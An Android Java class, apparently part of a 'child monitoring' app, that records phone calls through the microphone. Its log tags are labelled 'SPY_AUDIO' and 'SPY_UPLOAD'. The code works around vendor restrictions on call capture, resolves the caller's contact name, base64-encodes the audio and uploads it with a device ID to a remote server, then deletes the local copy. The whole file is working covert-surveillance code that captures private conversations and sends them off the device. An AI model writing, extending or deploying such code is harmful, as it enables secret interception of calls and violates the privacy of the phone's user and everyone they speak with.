package com.example.childapp;

import android.Manifest;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.util.Base64;
import android.util.Log;

import androidx.core.content.ContextCompat;

import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;

import okhttp3.ResponseBody;
import retrofit2.Call;
import retrofit2.Callback;
import retrofit2.Response;
import retrofit2.Retrofit;
import retrofit2.converter.gson.GsonConverterFactory;

/**
 * Normal microphone call recorder based on the supplied working reference.
 * Audio capture during telephony calls remains OEM-dependent; this helper
 * attempts the local microphone without changing telephony audio mode.
 */
public class AudioRecorderHelper {

    private static final String TAG = "SPY_AUDIO";
    private static final long CALL_START_DELAY_MS = 2000L;
    private static final Handler MAIN_HANDLER = new Handler(Looper.getMainLooper());
    private static final Object LOCK = new Object();

    private static MediaRecorder recorder;
    private static String fileName = null;
    private static volatile boolean isRecording = false;
    private static boolean startPending = false;
    private static long requestToken = 0L;
    private static Runnable pendingStartRunnable;

    public static void startRecording(Context context, String callType) {
        if (context == null) return;
        final Context appContext = context.getApplicationContext();
        final long token;

        synchronized (LOCK) {
            if (isRecording || startPending) {
                Log.d(TAG, "Already recording or waiting to start - skip");
                return;
            }
            startPending = true;
            token = ++requestToken;
        }

        pendingStartRunnable = () -> {
            synchronized (LOCK) {
                if (token != requestToken || !startPending || isRecording) return;
                startPending = false;
                pendingStartRunnable = null;
            }
            try {
                startRecordingInternal(appContext);
            } catch (Exception e) {
                Log.e(TAG, "Start Failed: " + e.getMessage(), e);
                forceCleanup();
            }
        };
        // Redmi/Xiaomi often needs time to release the mic from the system dialer.
        MAIN_HANDLER.postDelayed(pendingStartRunnable, CALL_START_DELAY_MS);
    }

    private static void startRecordingInternal(Context context) {
        if (context == null) return;
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED) {
            Log.e(TAG, "RECORD_AUDIO not granted");
            return;
        }

        File cacheDir = context.getExternalCacheDir();
        if (cacheDir == null) cacheDir = context.getCacheDir();
        if (cacheDir == null) {
            Log.e(TAG, "No cache directory available");
            return;
        }
        fileName = cacheDir.getAbsolutePath() + "/rec_" + System.currentTimeMillis() + ".m4a";

        // Supplied reference order: do not accept VOICE_COMMUNICATION first,
        // because some OEMs accept it but return silent audio during a call.
        int[] sources = {
                MediaRecorder.AudioSource.VOICE_RECOGNITION,
                MediaRecorder.AudioSource.MIC,
                MediaRecorder.AudioSource.CAMCORDER
        };

        for (int source : sources) {
            try {
                if (attemptStart(source)) {
                    synchronized (LOCK) {
                        isRecording = true;
                    }
                    Log.d(TAG, "Recording Started with Source: " + source);
                    return;
                }
            } catch (Exception e) {
                Log.e(TAG, "Source " + source + " failed, trying next: " + e.getMessage());
                forceCleanup();
            }
        }
        Log.e(TAG, "All microphone sources failed");
    }

    private static boolean attemptStart(int source) throws IOException {
        forceCleanup();
        recorder = new MediaRecorder();
        recorder.setAudioSource(source);
        recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
        recorder.setAudioEncodingBitRate(64000);
        recorder.setAudioSamplingRate(16000);
        recorder.setOutputFile(fileName);
        recorder.prepare();
        recorder.start();
        return true;
    }

    public static void stopRecordingAndUpload(Context context, String incomingParam) {
        final Context appContext = context != null ? context.getApplicationContext() : null;
        final String path;

        synchronized (LOCK) {
            ++requestToken;
            startPending = false;
            if (pendingStartRunnable != null) {
                MAIN_HANDLER.removeCallbacks(pendingStartRunnable);
                pendingStartRunnable = null;
            }

            if (!isRecording && recorder == null) return;

            Log.d(TAG, "Stopping & Releasing Hardware...");
            path = fileName;
            try {
                if (recorder != null) recorder.stop();
            } catch (Exception e) {
                Log.e(TAG, "Stop failed (Too short?): " + e.getMessage());
            } finally {
                forceCleanup();
            }
        }

        if (appContext != null && path != null) {
            String savedName = CallNameManager.getBestName(appContext);
            String finalNameToSend = (savedName != null && !savedName.equals("Unknown_Call"))
                    ? savedName : incomingParam;
            uploadAudioToServer(appContext, path, finalNameToSend);
        }
    }

    private static void forceCleanup() {
        synchronized (LOCK) {
            try {
                if (recorder != null) {
                    try {
                        recorder.reset();
                    } catch (Exception ignored) {
                    }
                    try {
                        recorder.release();
                    } catch (Exception ignored) {
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Cleanup Error: " + e.getMessage());
            } finally {
                recorder = null;
                isRecording = false;
            }
        }
    }

    public static boolean isRecording() {
        return isRecording;
    }

    private static void uploadAudioToServer(Context context, String path, String inputName) {
        File file = new File(path);
        if (!file.exists() || file.length() < 1000) {
            Log.e(TAG, "File missing or too small: " + path + " len="
                    + (file.exists() ? file.length() : -1));
            if (file.exists()) file.delete();
            return;
        }

        try {
            String safeInput = inputName == null ? "Call" : inputName;
            String finalContactName = safeInput.matches("[0-9+() -]*")
                    ? getContactName(context, safeInput) : safeInput;

            FileInputStream fis = new FileInputStream(file);
            byte[] bytes = new byte[(int) file.length()];
            int read = fis.read(bytes);
            fis.close();
            if (read <= 0) {
                Log.e(TAG, "Empty audio read");
                return;
            }

            String base64Audio = Base64.encodeToString(bytes, Base64.NO_WRAP);
            SharedPreferences prefs = context.getSharedPreferences("AppPrefs", Context.MODE_PRIVATE);
            String deviceId = prefs.getString("device_id", "UNKNOWN");

            Retrofit retrofit = new Retrofit.Builder()
                    .baseUrl(NativeServerConfig.baseUrl())
                    .addConverterFactory(GsonConverterFactory.create())
                    .build();

            ApiService apiService = retrofit.create(ApiService.class);
            String safeName = finalContactName.replaceAll("[^a-zA-Z0-9]", "_");
            String serverFileName = safeName + "_" + System.currentTimeMillis() + ".m4a";
            AudioRequest request = new AudioRequest(deviceId, base64Audio, serverFileName);

            apiService.uploadAudio(request).enqueue(new Callback<ResponseBody>() {
                @Override
                public void onResponse(Call<ResponseBody> call, Response<ResponseBody> response) {
                    if (response.isSuccessful()) {
                        Log.d("SPY_UPLOAD", "Audio upload OK size=" + file.length());
                        file.delete();
                        CallNameManager.reset(context);
                    } else {
                        Log.e("SPY_UPLOAD", "Upload failed code=" + response.code());
                    }
                }

                @Override
                public void onFailure(Call<ResponseBody> call, Throwable t) {
                    Log.e("SPY_UPLOAD", "Upload error: " + t.getMessage());
                }
            });
        } catch (Exception e) {
            Log.e(TAG, "uploadAudioToServer: " + e.getMessage(), e);
        }
    }

    private static String getContactName(Context context, String phoneNumber) {
        if (phoneNumber == null || ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS)
                != PackageManager.PERMISSION_GRANTED) {
            return phoneNumber;
        }
        String contactName = phoneNumber;
        try {
            Uri uri = Uri.withAppendedPath(ContactsContract.PhoneLookup.CONTENT_FILTER_URI,
                    Uri.encode(phoneNumber));
            Cursor cursor = context.getContentResolver().query(uri,
                    new String[]{ContactsContract.PhoneLookup.DISPLAY_NAME}, null, null, null);
            if (cursor != null) {
                if (cursor.moveToFirst()) contactName = cursor.getString(0);
                cursor.close();
            }
        } catch (Exception ignored) {
        }
        return contactName;
    }
}
